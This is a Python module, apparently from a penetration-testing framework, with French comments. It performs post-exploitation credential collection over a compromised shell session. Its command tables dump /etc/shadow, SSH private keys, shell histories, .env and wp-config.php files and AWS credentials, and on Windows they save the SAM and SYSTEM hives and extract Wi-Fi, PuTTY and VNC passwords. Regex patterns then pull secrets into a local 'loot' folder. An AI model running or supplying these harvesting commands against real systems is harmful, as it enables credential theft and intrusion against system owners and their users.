"""
Module  : collection.py
Description : Collecte post-exploitation — credentials, clés SSH, historique,
              configs de bases de données, variables d'environnement sensibles.
              Tout est archivé dans un dossier loot structuré.
"""

import os
import json
import datetime
import re
from typing import Dict, List, Any

try:
    from tool_style import ToolStyle
except ImportError:
    class ToolStyle:
        def notify_info(self, m):    print(f"[*] {m}")
        def notify_success(self, m): print(f"[+] {m}")
        def notify_warning(self, m): print(f"[!] {m}")
        def notify_error(self, m):   print(f"[-] {m}")
        def notify_found(self, m):   print(f"[>>] {m}")

from shell_session import ShellSession

LOOT_BASE = os.path.join(os.path.expanduser("~"), "penops_loot")

# Patterns de détection de secrets dans les fichiers de config
_SECRET_PATTERNS = [
    (r"password\s*[=:]\s*['\"]?([^\s'\"#\n]+)", "password"),
    (r"passwd\s*[=:]\s*['\"]?([^\s'\"#\n]+)",   "passwd"),
    (r"secret\s*[=:]\s*['\"]?([^\s'\"#\n]+)",   "secret"),
    (r"api[_-]?key\s*[=:]\s*['\"]?([^\s'\"#\n]+)", "api_key"),
    (r"token\s*[=:]\s*['\"]?([^\s'\"#\n]+)",    "token"),
    (r"db[_-]?pass\s*[=:]\s*['\"]?([^\s'\"#\n]+)", "db_password"),
    (r"mysql[_-]?pass\s*[=:]\s*['\"]?([^\s'\"#\n]+)", "mysql_password"),
    (r"private[_-]?key\s*[=:]\s*['\"]?([^\s'\"#\n]+)", "private_key"),
]

# Fichiers et répertoires cibles pour la collecte
_LINUX_TARGETS = {
    "shadow":      "cat /etc/shadow 2>/dev/null",
    "passwd":      "cat /etc/passwd 2>/dev/null",
    "sudoers":     "cat /etc/sudoers 2>/dev/null",
    "ssh_keys":    "find /home /root -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null | xargs cat 2>/dev/null",
    "auth_keys":   "find /home /root -name 'authorized_keys' 2>/dev/null | xargs cat 2>/dev/null",
    "bash_history":"find /home /root -name '.bash_history' 2>/dev/null | xargs cat 2>/dev/null",
    "zsh_history": "find /home /root -name '.zsh_history' 2>/dev/null | xargs cat 2>/dev/null",
    "env_files":   "find / -name '.env' -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | xargs cat 2>/dev/null",
    "db_configs":  "find / -name '*.conf' -name '*.cfg' -name '*.ini' -not -path '/proc/*' 2>/dev/null | xargs grep -l 'password\\|passwd\\|secret' 2>/dev/null | head -10 | xargs cat 2>/dev/null",
    "wp_config":   "find / -name 'wp-config.php' 2>/dev/null | xargs cat 2>/dev/null",
    "aws_creds":   "cat ~/.aws/credentials 2>/dev/null",
    "git_config":  "find /home /root -name '.gitconfig' 2>/dev/null | xargs cat 2>/dev/null",
    "ssh_config":  "cat ~/.ssh/config 2>/dev/null",
    "crontabs":    "cat /etc/crontab 2>/dev/null; ls /etc/cron.d/ 2>/dev/null | xargs -I{} cat /etc/cron.d/{} 2>/dev/null",
    "hosts":       "cat /etc/hosts 2>/dev/null",
    "resolv":      "cat /etc/resolv.conf 2>/dev/null",
    "mail":        "ls /var/mail/ 2>/dev/null",
}

_WINDOWS_TARGETS = {
    "sam":           "reg save HKLM\\SAM C:\\Windows\\Temp\\sam.hive 2>nul",
    "system_hive":   "reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.hive 2>nul",
    "unattend":      "type C:\\Windows\\Panther\\Unattend.xml 2>nul",
    "sysprep":       "type C:\\Windows\\System32\\sysprep\\sysprep.xml 2>nul",
    "vnc_pass":      'reg query "HKCU\\Software\\ORL\\WinVNC3\\Password" 2>nul',
    "putty_sessions": 'reg query HKCU\\Software\\SimonTatham\\PuTTY\\Sessions /s 2>nul | findstr /i "hostname password"',
    "wifi_passwords": "for /f \"tokens=1,2 delims=:\" %i in ('netsh wlan show profiles') do (netsh wlan show profile name=%j key=clear 2>nul | findstr Key)",
    "powershell_history": 'type "%APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt" 2>nul',
    "hosts":         "type C:\\Windows\\System32\\drivers\\etc\\hosts",
    "env_secrets":   "set | findstr /i \"pass secret key token api\"",
}


class DataCollector:

    def __init__(self, session: ShellSession):
        self.session   = session
        self.style     = ToolStyle()
        self.loot_dir  = ""
        self.loot: Dict[str, Any] = {}

    # ── Point d'entrée ──────────────────────────────────────────────────────
    def collect(self, platform: str = "linux") -> Dict[str, Any]:
        """Lance la collecte complète et retourne le loot structuré."""
        self._init_loot_dir()
        self.style.notify_info(f"Collecte en cours — loot dans {self.loot_dir}")

        targets = _LINUX_TARGETS if platform == "linux" else _WINDOWS_TARGETS
        for name, cmd in targets.items():
            self.style.notify_info(f"  [{name}]...")
            out, _ = self.session.exec(cmd, timeout=20)
            if out.strip():
                self.loot[name] = out
                self._save(name, out)
                self.style.notify_found(f"  {name} : {len(out)} bytes collectés")

        # Extraction des secrets
        self.loot["secrets"] = self._extract_secrets()
        self._save("secrets_summary", json.dumps(self.loot["secrets"], indent=2))

        # Résumé
        self.loot["summary"] = {
            "target":     self.session.target,
            "platform":   platform,
            "collected":  list(self.loot.keys()),
            "secrets":    len(self.loot["secrets"]),
            "loot_dir":   self.loot_dir,
            "timestamp":  datetime.datetime.now().isoformat(),
        }

        self.style.notify_success(
            f"Collecte terminée — {len(self.loot)} élément(s), "
            f"{len(self.loot['secrets'])} secret(s) détecté(s)."
        )
        return self.loot

    # ── Extraction de secrets ────────────────────────────────────────────────
    def _extract_secrets(self) -> List[Dict]:
        """Parse tous les éléments collectés pour extraire des credentials."""
        secrets = []
        for source, content in self.loot.items():
            if not isinstance(content, str):
                continue
            for pattern, kind in _SECRET_PATTERNS:
                for match in re.finditer(pattern, content, re.IGNORECASE):
                    val = match.group(1).strip()
                    # Filtrer les valeurs trop courtes ou évidemment vides
                    if len(val) < 3 or val in ("null", "none", "false", "true", "0", ""):
                        continue
                    secrets.append({
                        "type":   kind,
                        "value":  val[:80],
                        "source": source,
                    })
        # Déduplique
        seen = set()
        deduped = []
        for s in secrets:
            key = f"{s['type']}:{s['value']}"
            if key not in seen:
                seen.add(key)
                deduped.append(s)
        return deduped

    # ── Gestion du dossier loot ───────────────────────────────────────────────
    def _init_loot_dir(self):
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        target_safe = (self.session.target or "local").replace(".", "_").replace(":", "_")
        self.loot_dir = os.path.join(LOOT_BASE, f"{target_safe}_{ts}")
        os.makedirs(self.loot_dir, exist_ok=True)

    def _save(self, name: str, content: str):
        path = os.path.join(self.loot_dir, f"{name}.txt")
        try:
            with open(path, "w", encoding="utf-8", errors="replace") as f:
                f.write(content)
        except Exception:
            pass

    # ── Affichage ────────────────────────────────────────────────────────────
    def display(self):
        secrets = self.loot.get("secrets", [])
        summary = self.loot.get("summary", {})
        print(f"\n{'='*60}")
        print(f"  COLLECTE — {summary.get('target', '?')}  [{summary.get('platform', '?').upper()}]")
        print(f"{'='*60}")
        print(f"  Loot dir : {summary.get('loot_dir', '?')}")
        print(f"  Éléments : {len(summary.get('collected', []))}")
        if secrets:
            print(f"\n  SECRETS DÉTECTÉS ({len(secrets)}) :")
            for s in secrets[:20]:
                print(f"    [{s['type']}] {s['value'][:60]}  (source: {s['source']})")
        else:
            print("\n  Aucun secret en clair détecté.")
        print()
